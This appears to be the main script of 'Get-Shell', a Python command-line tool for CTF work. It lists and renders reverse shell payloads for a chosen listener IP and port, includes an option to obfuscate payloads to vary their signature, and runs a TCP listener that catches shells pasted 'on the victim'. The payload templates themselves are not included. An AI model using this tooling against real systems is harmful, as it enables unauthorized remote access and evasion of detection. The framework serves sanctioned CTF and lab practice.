#!/usr/bin/env python3
"""Get-Shell: the ultimate CTF reverse shell framework.

CLI overview
------------
    getshell.py list   [--os linux|windows] [--category terminal|web|...]
    getshell.py gen    <name> --lport <port> [--lip <ip> | --auto-ip | -i <iface>]
                       [--obfuscate] [--copy]
    getshell.py listen --lport <port> [--lhost 0.0.0.0] [--upgrade]
    getshell.py ifaces

Adding a new payload
--------------------
    1. Create `payloads/<os>/<your_name>.py`.
    2. Subclass `payloads.base.Payload`, set `name`, `os`, `category`,
       `description`, `template` (with `{{LIP}}` / `{{LPORT}}` /
       `{{VAR_*}}` placeholders).
    3. Done - the loader picks it up on next run.
"""

import argparse
import os
import sys

# Make the project importable regardless of CWD - users sometimes run
# `python /path/to/getshell.py ...` from elsewhere.
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from core import ui                                  # noqa: E402
from core.loader import discover_payloads            # noqa: E402
from core.network import get_ip, list_interfaces     # noqa: E402
from core.tips import random_tip                     # noqa: E402
from listeners.tcp_listener import listen as run_listener  # noqa: E402


# --- Subcommand handlers ---------------------------------------------------

def cmd_list(args, payloads):
    rows = [p for p in payloads.values() if p.matches(args.os, args.category)]
    if not rows:
        ui.warn("No payloads match the given filters.")
        return 0

    ui.section("Available payloads")
    name_w = max(len(p.name) for p in rows)
    for p in sorted(rows, key=lambda x: (x.os, x.name)):
        print(f"  {p.name:<{name_w}}  [{p.os:<7}/{p.category:<10}]  {p.description}")
    print()
    return 0


def cmd_gen(args, payloads):
    if args.name not in payloads:
        ui.error(f"Unknown payload '{args.name}'. Try `list` for the full set.")
        return 2

    payload = payloads[args.name]

    # --- Resolve LIP -------------------------------------------------------
    lip = args.lip
    if not lip:
        try:
            lip = get_ip(interface=args.iface)
        except RuntimeError as exc:
            ui.error(str(exc))
            return 2
        suffix = f" (iface {args.iface})" if args.iface else ""
        ui.info(f"Auto-detected LIP = {lip}{suffix}")

    # --- Render -----------------------------------------------------------
    rendered = payload.render(lip=lip, lport=args.lport, obfuscate=args.obfuscate)

    ui.section(f"{payload.name}  [{payload.os}/{payload.category}]")
    print(rendered)
    print()

    # --- Optional clipboard copy ------------------------------------------
    if args.copy:
        if ui.copy_to_clipboard(rendered):
            ui.success("Payload copied to clipboard.")
        else:
            ui.warn("Clipboard copy unavailable (install `pyperclip`).")

    # --- Post-exploitation tip --------------------------------------------
    ui.info(f"Tip: {random_tip()}")

    # --- Optional chained listener ----------------------------------------
    # If --upgrade was set without --listen we'd silently ignore it,
    # which is confusing. Tell the user instead.
    if args.upgrade and not args.listen:
        ui.warn("`--upgrade` requires `--listen`; ignoring.")

    if args.listen:
        ui.section(f"Listener on {args.lhost}:{args.lport}")
        ui.info("Paste the payload above on the victim, then wait for the connection.")
        run_listener(host=args.lhost, port=args.lport, upgrade=args.upgrade)

    return 0


def cmd_listen(args, _payloads):
    run_listener(host=args.lhost, port=args.lport, upgrade=args.upgrade)
    return 0


def cmd_ifaces(_args, _payloads):
    ifaces = list_interfaces()
    if not ifaces:
        ui.warn("psutil not installed - cannot enumerate interfaces. "
                "Run `pip install psutil`.")
        return 1
    ui.section("Network interfaces")
    width = max(len(name) for name, _ in ifaces)
    for name, ip in ifaces:
        print(f"  {name:<{width}}  {ip}")
    print()
    return 0


# --- argparse wiring -------------------------------------------------------

def build_parser():
    parser = argparse.ArgumentParser(
        prog="getshell",
        description="Modular CTF reverse shell generator and listener.",
    )
    sub = parser.add_subparsers(dest="cmd", required=True)

    # ---- list ----
    p_list = sub.add_parser("list", help="List available payloads (with filters).")
    p_list.add_argument("--os", choices=["linux", "windows", "any"], default=None,
                        help="Filter by target OS.")
    p_list.add_argument("--category", default=None,
                        help="Filter by category (terminal, web, staged, ...).")
    p_list.set_defaults(func=cmd_list)

    # ---- gen ----
    p_gen = sub.add_parser("gen", help="Generate a payload.")
    p_gen.add_argument("name", help="Payload name (see `list`).")
    p_gen.add_argument("--lip", help="Listener IP. Omit to auto-detect.")
    p_gen.add_argument("-i", "--iface",
                       help="Use this network interface for auto-IP (e.g. tun0, eth0).")
    p_gen.add_argument("--auto-ip", action="store_true",
                       help="Force auto IP detection (default when --lip is omitted).")
    p_gen.add_argument("--lport", type=int, required=True, help="Listener port.")
    p_gen.add_argument("--obfuscate", action="store_true",
                       help="Inject junk code / vary signature.")
    p_gen.add_argument("--copy", action="store_true",
                       help="Copy the rendered payload to clipboard (needs pyperclip).")
    # Combined workflow: render the payload AND immediately start a
    # listener on --lport, so the operator can paste the payload on the
    # victim and catch the shell in one shot.
    p_gen.add_argument("--listen", action="store_true",
                       help="After generating, start a TCP listener on --lport.")
    p_gen.add_argument("--upgrade", action="store_true",
                       help="With --listen: auto-send PTY upgrade on connect.")
    p_gen.add_argument("--lhost", default="0.0.0.0",
                       help="With --listen: bind address (default 0.0.0.0).")
    p_gen.set_defaults(func=cmd_gen)

    # ---- listen ----
    p_listen = sub.add_parser("listen", help="Start a multi-threaded TCP listener.")
    p_listen.add_argument("--lhost", default="0.0.0.0", help="Listener bind address.")
    p_listen.add_argument("--lport", type=int, required=True, help="Listener port.")
    p_listen.add_argument("--upgrade", action="store_true",
                          help="Auto-send PTY upgrade payload on connect.")
    p_listen.set_defaults(func=cmd_listen)

    # ---- ifaces ----
    p_iface = sub.add_parser("ifaces", help="List local interfaces and their IPv4s.")
    p_iface.set_defaults(func=cmd_ifaces)

    return parser


def main(argv=None):
    ui.banner()
    parser = build_parser()
    args = parser.parse_args(argv)

    payloads = discover_payloads()
    if not payloads:
        ui.warn("No payloads were discovered. Check the `payloads/` directory.")

    try:
        return args.func(args, payloads)
    except KeyboardInterrupt:
        ui.warn("Aborted.")
        return 130


if __name__ == "__main__":
    sys.exit(main())
